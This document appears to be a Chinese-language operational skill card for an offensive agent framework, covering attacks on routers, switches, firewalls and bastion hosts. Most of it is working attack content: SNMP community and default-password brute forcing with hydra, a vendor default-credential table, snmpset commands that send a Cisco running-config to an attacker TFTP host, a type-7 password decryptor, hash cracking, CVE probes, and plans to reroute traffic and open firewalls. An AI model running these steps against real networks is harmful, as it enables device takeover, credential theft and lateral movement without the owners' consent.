---
name: network-security-device
aliases: ["交换机默认口令进得去吗", "防火墙管理口能登吗", "堡垒机弱口令试一下", "snmp读出设备配置"]
description: >-
  网络设备与安全设备（交换机/路由器/防火墙/VPN 网关/堡垒机/WAF/日志审计）暴露管理面时用。
  触发：161/udp SNMP 有响应、22/23/443/8443/8080 管理口开放、`SSH-2.0-Cisco-1.25` 或 `Huawei` / `H3C` / `Juniper` banner、
  `snmpwalk ... 1.3.6.1.2.1.1` 回 `sysDescr`、4786 回 Smart Install 探测包。
  产出：设备型号+固件、设备配置原文（含可复用凭据）、本地账号、网络拓扑。
group: nonweb
chain_stage: ② 边界突破·网络设备面
absorbed:
  - edge-social §1.7–§1.8（ACL 绕过、配置里的凭据、本地账号、SNMP）
  - network-device-rce-pack-2026 / cisco-networking-cve-pack-2026 / appliance-fleet-pentest
  - CISCO-CONFIG-COPY-MIB 取配置、CDP/LLDP 拓扑还原
version: 1.0.0
---

# 网络设备与安全设备（SNMP / 管理口 / 防火墙）

## 一、触发信号
- SNMP 面：161/udp 有响应；`snmpwalk -v2c -c <COMM> <TARGET> 1.3.6.1.2.1.1` 回 `sysDescr`（型号与固件版本直接写在里面）；162/udp trap 端口同段开放。
- 管理面：22 回 `SSH-2.0-Cisco-1.25`、`SSH-2.0-Huawei`、`SSH-2.0-H3C`、`SSH-2.0-Juniper`；23 telnet 开放；443/8443/8080/8081/8888 回登录框。
- 特征端口：4786（Cisco Smart Install）、830（NETCONF）、41443/44443（部分国厂）、8089（深信服类）。
- 拓扑旁证：`tcpdump -ni any vrrp or hsrp` 抓到组播 224.0.0.18/224.0.0.2 → 这里有网关设备；`arp-scan` 出现同一 OUI 密集地址。
- 安全设备信号：WAF 拦截页带厂商特征、堡垒机登录页、日志审计的 8089/8443、准入系统的重定向。
## 二、判据
| 级别 | 判定 | 门槛 |
|---|---|---|
| `confirmed` | 拿到设备管理面（口令或漏洞）**且** 取到配置原文或等价信息（`show run` / `display current-config` / `sysDescr`+`ifTable` 全量） | 两项齐：进入管理面 + 配置内容落盘 |
| `unverified` | 型号、固件、SNMP community 都钉住，只读到只读 MIB，没进管理面、没写权限 | 有版本与 community，无配置原文 |
| `hint` | 扫到管理口开放或 SNMP 超时但回 ICMP，型号未知 | 只记"疑似网络设备" |
| `false-positive` | 蜜罐（sysDescr 与 ifTable 数量矛盾、同一 IP 上三种厂商 OID 都有值）、纯 Web 主机的 8080 被当成管理面 | OID 响应互相矛盾即判假 |

硬门槛：只有 SNMP 读权限（community 可读不可写）时只能算 `unverified`，报告里写"只读信息面"。配置原文里出现可用凭据才升到 `confirmed` 的凭据价值。
## 三、命令
### 3.1 发现与型号（先认设备，再谈打法）
```bash
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt -i hosts.txt
for c in public private cisco admin rocomm rwcomm '<COMPANY>' '<COMPANY>123'; do
  echo "== $c"; snmpwalk -v2c -c "$c" -t 3 -r 2 <TARGET> 1.3.6.1.2.1.1 2>/dev/null | head -8
done
nmap -Pn -sU -p161 --script snmp-info <TARGET>
nmap -Pn -p22,23,443,8443,8080,4786,830 -sV --version-light <TARGET>
ssh -o BatchMode=yes -o ConnectTimeout=5 probe@<TARGET> 2>&1 | head -3   # banner 拿厂商
```
关键 OID（一个都别漏，型号/序列/固件全在这）：
```bash
snmpwalk -v2c -c <COMM> <TARGET> 1.3.6.1.2.1.1.1      # sysDescr：厂商+型号+固件
snmpwalk -v2c -c <COMM> <TARGET> 1.3.6.1.2.1.1.5      # sysName
snmpwalk -v2c -c <COMM> <TARGET> 1.3.6.1.2.1.2.2.1.2  # ifDescr：接口清单＝拓扑轮廓
snmpwalk -v2c -c <COMM> <TARGET> 1.3.6.1.4.1.9.9.23.1.2.1.1.6   # CISCO-CDP-MIB 邻居地址
snmpwalk -v2c -c <COMM> <TARGET> 1.0.8802.1.1.2.1.4.1.1.9        # LLDP 邻居系统名（通用）
snmpwalk -v2c -c <COMM> <TARGET> 1.3.6.1.4.1.2011.2.23.1.1       # 华为设备信息
snmpwalk -v2c -c <COMM> <TARGET> 1.3.6.1.4.1.25506.2.6.1.1.1     # H3C 设备信息
snmpwalk -v2c -c <COMM> <TARGET> 1.3.6.1.4.1.12356.101.1         # Fortinet
snmpwalk -v2c -c <COMM> <TARGET> 1.3.6.1.4.1.2636.3.1.2          # Juniper
```
拿到一个 `CDP/LLDP` 邻居表就等于拿到一张网络图：沿着邻居继续 `snmpwalk`，能把整片网络设备串起来，不用扫端口。
### 3.2 默认口令（先判有没有锁定策略，再决定试几个）
```bash
# Cisco：先看有没有 login block-for（有则每次 ≤3 次）
ssh admin@<TARGET> 'show running-config | include login block-for' 2>&1 | head -3
hydra -C /usr/share/seclists/Passwords/default-credentials/Default-Creds.csv ssh://<TARGET>
hydra -l admin -P pass.txt -t 2 -W 3 -f <TARGET> http-post-form "/login.cgi:username=^USER^&password=^PASS^:F=invalid"
nmap -Pn -p443 --script http-default-accounts <TARGET>
```
常用出厂口令（只试与型号匹配的那几组，海投会锁）：

| 设备 | 默认账号 / 口令 | 入口特征 |
|---|---|---|
| Cisco IOS / IOS XE | `cisco/cisco`、`admin/admin`，enable 常为 `cisco` | `/+CSCOE+/`、`/webui/`、SSH banner `Cisco-1.25` |
| Huawei VRP | `admin/Admin@123`、`admin/admin` | `SSH-2.0-Huawei`、`/login.cgi` |
| H3C / 新华三 | `admin/Admin@123`、`admin/h3c` | `SSH-2.0-H3C`、`/wnm/login` |
| Juniper ScreenOS / Junos | `netscreen/netscreen`、`root/`（空） | `Juniper` 证书、`/index.html` |
| Fortinet FortiGate | `admin/`（空） | `/login?redir=/ng` |
| Palo Alto PAN-OS | `admin/admin` | `/php/login.php` |
| pfSense / OPNsense | `admin/pfsense`、`root/opnsense` | `/index.php` 带 `CSRF` 表单 |
| MikroTik RouterOS | `admin/`（空） | `/webfig/`、`/rest/` |
| 深信服 Sangfor | `admin/Admin@123`、`admin/sangfor` | `/cgi-bin/login`、`/por/login_psw.csp` |
| 天融信 TopSec | `superman/talent`、`admin/admin` | `/cgi/maincgi.cgi` |
| 绿盟 NSFOCUS | `admin/nsfocus`、`webadmin/webserver` | `/login.php`、`/api/` |
| 安恒 / 启明星辰 | `admin/admin`、`admin/dbappadmin` | 堡垒机 `/fort/`、WAF `/login` |
### 3.3 SNMP 读配置（写权限才是真突破）
```bash
# 判读写：v2c 能 set 成功 = community 是 RW，这是设备级高权
snmpset -v2c -c <COMM> <TARGET> 1.3.6.1.2.1.1.4.0 s 'ops' && echo "RW community"
snmpwalk -v2c -c <COMM> <TARGET> 1.3.6.1.4.1.9.9.96.1.1.1.1.2    # 已存在的 copy 记录
```
Cisco 走 `CISCO-CONFIG-COPY-MIB`，把 `running-config` 推到我们的 TFTP：
```bash
# <VPS> 上先起 TFTP 服务
sudo atftpd --daemon --port 69 --logfile - /srv/tftp && tcpdump -ni any udp port 69 -w cfg.pcap
# 再 snmpset 触发（最后一列的 1 = active；4 = runningConfig，1 = networkFile）
snmpset -v2c -c <COMM> <TARGET> \
  1.3.6.1.4.1.9.9.96.1.1.1.1.2.101 i 1 \
  1.3.6.1.4.1.9.9.96.1.1.1.1.3.101 i 4 \
  1.3.6.1.4.1.9.9.96.1.1.1.1.4.101 i 1 \
  1.3.6.1.4.1.9.9.96.1.1.1.1.5.101 a <VPS> \
  1.3.6.1.4.1.9.9.96.1.1.1.1.6.101 s cisco.cfg \
  1.3.6.1.4.1.9.9.96.1.1.1.1.14.101 i 1
# 结果列：1=successful 2=failed 3=inProgress 4=noSuchFile
snmpget -v2c -c <COMM> <TARGET> 1.3.6.1.4.1.9.9.96.1.1.1.1.10.101
```
非 Cisco 设备走登录后的原生命令（SNMP 拿不到配置）：
```bash
ssh admin@<TARGET> 'display current-configuration'          # 华为 VRP
ssh admin@<TARGET> 'display current-configuration | include password|cipher'   # H3C
ssh admin@<TARGET> 'show configuration | display set'       # Juniper
ssh admin@<TARGET> 'show full-configuration'                # FortiGate
ssh admin@<TARGET> 'show running-config'                    # Cisco
```
### 3.4 从配置里挖凭据（设备的真实价值）
```bash
grep -Ei 'username|password|secret|community|pre-shared|key-string|snmp-server host|radius|tacacs|ldap|bind|service-password' cfg.txt | head -60
```
逐类处理：
```python
# Cisco type 7：可逆（seed 两位十六进制 + XOR）
key = "dsfd;kfoA,.iyewrkldJKDHSUB"
def dec7(s):
    s = s.strip(); seed = int(s[:2]); out = ""
    for i in range(2, len(s), 2):
        out += chr(int(s[i:i+2], 16) ^ ord(key[(seed + (i-2)//2) % len(key)]))
    return out
print(dec7("<TYPE7_VALUE>"))
```
```bash
# 不可逆的走爆破：Cisco type 5 / 9、md5crypt、sha512crypt
john --format=cisco --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --format=juniper hashes.txt                    # Juniper $9$
hashcat -m 500 -a 0 md5crypt.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
```
- **FortiGate `ENC` 值**：只用设备自身密钥可解，离线不做；已在设备上就直接 `config system admin / edit x / set password` 覆盖或从 `execute backup` 出来的配置里对照。
- **华为 / H3C**：`cipher` 可逆（设备算法 + 固定密钥），`irreversible-cipher` 不可逆；后者改不改读不到，转去用同配置文件里的 SNMP community、RADIUS 密钥、IPsec PSK。
- **真正能横向的三类**：RADIUS/TACACS `shared secret`、802.1X `key-string`、IPsec `pre-shared-key`。拿到 PSK 就能伪造认证、解 802.1X、进站点间隧道。
- **本地用户表**：`show system admin` / `display local-user` / `tmsh list auth user`，注意 `trusthost` 为空或 `0.0.0.0` 的账号＝任意源可登。
### 3.5 设备本体的 RCE 面（有就顺手打）
```bash
# Cisco Smart Install（4786）：config 拉取/写入，广泛存在于老 IOS
python3 siet.py -g -i <TARGET>              # 先取 device ID / 配置片段
# Cisco IOS XE Web UI（CVE-2023-20198 + 20273）：先判 Web UI 在不在
curl -sk -o /dev/null -w '%{http_code}\n' "https://<TARGET>/webui/logoutconfirm.html?logon_hash=1"
curl -sk -X POST "https://<TARGET>/webui/logonconfirm" -H 'Content-Type: application/x-www-form-urlencoded' -d 'menu=1'
# Juniper J-Web（CVE-2023-36844/36845）
curl -sk -o /dev/null -w '%{http_code}\n' "https://<TARGET>/webauth_operation.php"
# 国厂面板/API 未授权（按型号查路径，统一先探接口清单）
curl -sk "https://<TARGET>/api/v1/status" ; curl -sk "https://<TARGET>/cgi-bin/luci/"
```
判据：`logonconfirm` 回体含 `Success`/`ok` 且 device 上出现非本人创建的 `priv 15` 账号 → 已有前人植入（官方 IOC 检法）；`webauth_operation.php` 回 JS 且能调 `getIP`/`getSoftware` → J-Web 面开。
## 四、升级路径
| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 配置里的 RADIUS / LDAP `bind` 账号 | 直接对 AD 做 LDAP 枚举与喷洒 | `ad-domain-dominance` |
| 配置里的 802.1X / IPsec PSK | 伪造认证或解密站点间流量 | `network-security-device` 复用它打同段设备 |
| 交换机管理面 | 镜像端口 / 改 VLAN / 改路由，把流量引到 `<VPS>` | 本卡 §3.4、`tunnel-c2` |
| 防火墙管理面 | 放行任意源进内网，或改 NAT 暴露内网服务 | `internal-pivot-scan` |
| SNMP 全量 + CDP/LLDP 邻居表 | 直接画出全网拓扑，不用扫 | `host-topology-recon` |
| 边界设备是 VPN 门户 | 转专用打法 | `vpn-edge-appliance` |
## 五、常见假阴性（这几条最容易判成"没洞"）
1. **`snmpwalk` 超时判"SNMP 关闭"**：设备 ACL 只放行管理网段，从办公网打必静默；换跳板机、加 `-t 5 -r 3`、先 `nc -zvu` 确认 udp 可达，再降级用 `snmpget` 单 OID 探。
2. **community 只试 `public/private`**：真实现场大量是公司名、`<缩写>ro`、`<缩写>rw`、拼音。用 seclists 全表 + 从域名/证书 CN 生成变体。
3. **默认口令试到设备锁定**：Cisco 的 `login block-for 60 attempts 5`、国厂 `auto-block` 都会封源。试前先看有没有该配置，`hydra` 把 `-t` 压到 2、`-W 3`。
4. **只打 443 就放弃**：管理面常在 8443、8080、8081、8888、8089；SNMP 之外还有 NETCONF 830、Telnet 23 可直接拿配置。
5. **把 VPN 门户当管理面**：防火墙上 443 多数是 VPN/门户，不是管理台；在 `vpn-edge-appliance` 里用门户打法，配置面走 SSH 或专用管理口。
6. **type 7 解出乱码就判"不是这个洞"**：乱码往往意味着它是 type 5/8/9，需要 `john --format=cisco`、`--format=sha512crypt`、`--format=juniper` 分别处理，不是解不出。
7. **只读 community 就宣布拿到设备**：读权限只能算信息面，`snmpset` 一次 OID 才是写权限证据。
## 六、清理与留痕
- 删本地账号：`no username svc-bak`、`undo local-user svc-bak`、`delete system admin svc-bak`、`tmsh delete auth user svc-bak`。
- 回滚 SNMP：`no snmp-server community <COMM> RW`；把自己加过的 `snmp-server host <VPS>` 删掉；`sysContact` 改回原值。
- 回滚网络改动：VLAN/ACL/静态路由/镜像口全部还原，改动前先 `show run` 落盘并记 `md5`，改完再对一遍差异。
- 关外带：停掉本机 TFTP/HTTP 服务，确认没有任何设备还在向我们周期回连。
- 留痕：型号+固件（从 `sysDescr` 原文抄）、进入方式（口令或 CVE）、配置原文路径、挖到的凭据清单（脱敏）、拓扑图（CDP/LLDP 邻居表导出的边）。落 `runs/netdev-<host>.md`。
## 七、与相邻卡的分工
本卡只做"网络设备与安全设备的管理面 + 配置面"，输出是凭据和拓扑，不是终点。域内身份与 ACL 滥用交 `ad-domain-dominance`；设备配成跳板之后的内网铺面交 `tunnel-c2` 与 `internal-pivot-scan`；同段里的 VPN 门户/邮件边界分别交 `vpn-edge-appliance`、`exchange-mail`；设备上的 Web 管理界面若是常规 Web 漏洞（SQLi、上传），回主链的 Web 专卡，本卡不重复打。
